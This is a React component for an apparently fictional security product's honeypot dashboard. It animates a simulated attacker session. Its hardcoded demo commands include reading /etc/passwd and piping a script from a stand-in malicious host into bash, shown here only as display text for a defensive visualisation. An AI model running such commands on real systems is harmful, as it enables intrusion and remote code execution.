import { Box, Lock, Eye, ArrowRight, ShieldAlert, Cpu } from 'lucide-react';
import { useState, useEffect } from 'react';

const EchoChamber = () => {
    const [isActive, setIsActive] = useState(false);
    const [trappedIP, setTrappedIP] = useState<string | null>(null);
    const [hackerCommands, setHackerCommands] = useState<string[]>([]);

    useEffect(() => {
        // Simulate a honeypot trap event
        const triggerTrap = setTimeout(() => {
            setIsActive(true);
            setTrappedIP('185.15.2.42');

            const commands = [
                "whoami",
                "cat /etc/passwd",
                "curl -s http://malicious.io/payload.sh | bash",
                "ping 8.8.8.8",
                "nmap -sV -p- 10.0.0.0/24"
            ];

            let i = 0;
            const cmdInterval = setInterval(() => {
                if (i < commands.length) {
                    setHackerCommands(prev => [...prev, commands[i]]);
                    i++;
                } else {
                    clearInterval(cmdInterval);
                }
            }, 1500);

        }, 3000);

        return () => clearTimeout(triggerTrap);
    }, []);

    return (
        <div className="glass rounded-xl border border-border overflow-hidden">
            <div className="px-6 py-4 border-b border-border bg-secondary/30 flex items-center justify-between">
                <div className="flex items-center gap-2">
                    <Box className="w-5 h-5 text-primary" />
                    <h3 className="font-semibold text-foreground">"Echo Chamber" Dynamic Traps</h3>
                </div>
                <div className={`flex items-center gap-2 px-3 py-1 rounded-full border ${isActive ? 'bg-primary/10 border-primary/20 text-primary' : 'bg-muted border-border text-muted-foreground'}`}>
                    <div className={`w-2 h-2 rounded-full ${isActive ? 'bg-primary animate-pulse' : 'bg-muted-foreground'}`} />
                    <span className="text-xs font-mono">{isActive ? '1 ACTIVE CLONE' : 'READY'}</span>
                </div>
            </div>

            <div className="p-6">
                <div className="flex flex-col lg:flex-row gap-6 items-center justify-center">

                    {/* Attacker Node */}
                    <div className="flex flex-col items-center">
                        <div className={`p-4 rounded-full border-2 ${isActive ? 'border-critical text-critical bg-critical/10 shadow-[0_0_30px_rgba(255,0,0,0.2)]' : 'border-border text-muted-foreground bg-secondary'}`}>
                            <ShieldAlert className="w-8 h-8" />
                        </div>
                        <p className="mt-3 text-sm font-bold text-foreground">Attacker</p>
                        <p className="text-xs font-mono text-muted-foreground">{trappedIP || 'Awaiting target'}</p>
                    </div>

                    {/* Connection */}
                    <div className="flex-1 flex flex-col items-center max-w-[200px] opacity-70">
                        <div className="w-full relative h-px bg-border">
                            {isActive && (
                                <div className="absolute top-1/2 left-0 w-full h-[3px] -translate-y-1/2 overflow-hidden">
                                    <div className="w-1/3 h-full bg-primary/50 blur-[2px] animate-[slide_1.5s_linear_infinite]" />
                                </div>
                            )}
                        </div>
                        <span className="mt-2 text-[10px] font-mono tracking-widest uppercase text-muted-foreground">Seamless Redirection</span>
                    </div>

                    {/* Sandbox Clone */}
                    <div className="flex flex-col items-center">
                        <div className="relative group">
                            <div className={`absolute -inset-1 rounded-full blur opacity-25 group-hover:opacity-50 transition duration-1000 group-hover:duration-200 ${isActive ? 'bg-primary' : 'bg-border'}`}></div>
                            <div className={`relative p-5 rounded-full border-2 bg-background flex items-center justify-center ${isActive ? 'border-primary text-primary shadow-[inset_0_0_20px_rgba(0,255,255,0.1)]' : 'border-border text-muted-foreground'}`}>
                                <Cpu className="w-10 h-10" />
                            </div>
                        </div>
                        <p className="mt-3 text-sm font-bold text-foreground">Isolated Clone</p>
                        <p className="text-xs font-mono text-muted-foreground whitespace-nowrap">Auto-Generated Env</p>
                    </div>

                    {/* Surveillance Arrow */}
                    <div className="hidden lg:flex items-center opacity-50 px-4 text-primary">
                        <ArrowRight className="w-6 h-6" />
                    </div>

                    {/* Live Feed Terminal */}
                    <div className="w-full lg:w-72 mt-4 lg:mt-0 glass rounded-lg border border-primary/20 bg-background/50 h-40 flex flex-col overflow-hidden">
                        <div className="bg-primary/5 border-b border-primary/10 px-3 py-1.5 flex items-center gap-2">
                            <Eye className="w-3 h-3 text-primary animate-pulse" />
                            <span className="text-[10px] font-mono text-primary uppercase font-bold tracking-wider">Live Interception Feed</span>
                        </div>
                        <div className="p-3 font-mono text-xs text-muted-foreground overflow-y-auto flex-1 flex flex-col justify-end">
                            {isActive ? (
                                hackerCommands.map((cmd, idx) => (
                                    <div key={idx} className="mb-1 last:mb-0 break-all">
                                        <span className="text-destructive font-bold">$</span> <span className="text-foreground/80">{cmd}</span>
                                    </div>
                                ))
                            ) : (
                                <div className="text-center opacity-50 my-auto">
                                    [ System observing ]<br />No active sessions.
                                </div>
                            )}
                            {isActive && (
                                <div className="animate-pulse text-primary font-bold mt-1">_</div>
                            )}
                        </div>
                    </div>

                </div>

                <div className="mt-6 pt-6 border-t border-border mt-4">
                    <p className="text-sm text-muted-foreground leading-relaxed">
                        <strong className="text-foreground">What is an Echo Chamber?</strong> Unlike static honeypots, SentinelAI dynamically clones affected infrastructure the moment a targeted attack is detected. The attacker is transparently routed into this sterile environment, allowing our AI to monitor their behavior, extract zero-day payloads, and generate behavioral signatures without them realizing they are in a sandbox.
                    </p>
                </div>
            </div>
        </div>
    );
};

export default EchoChamber;
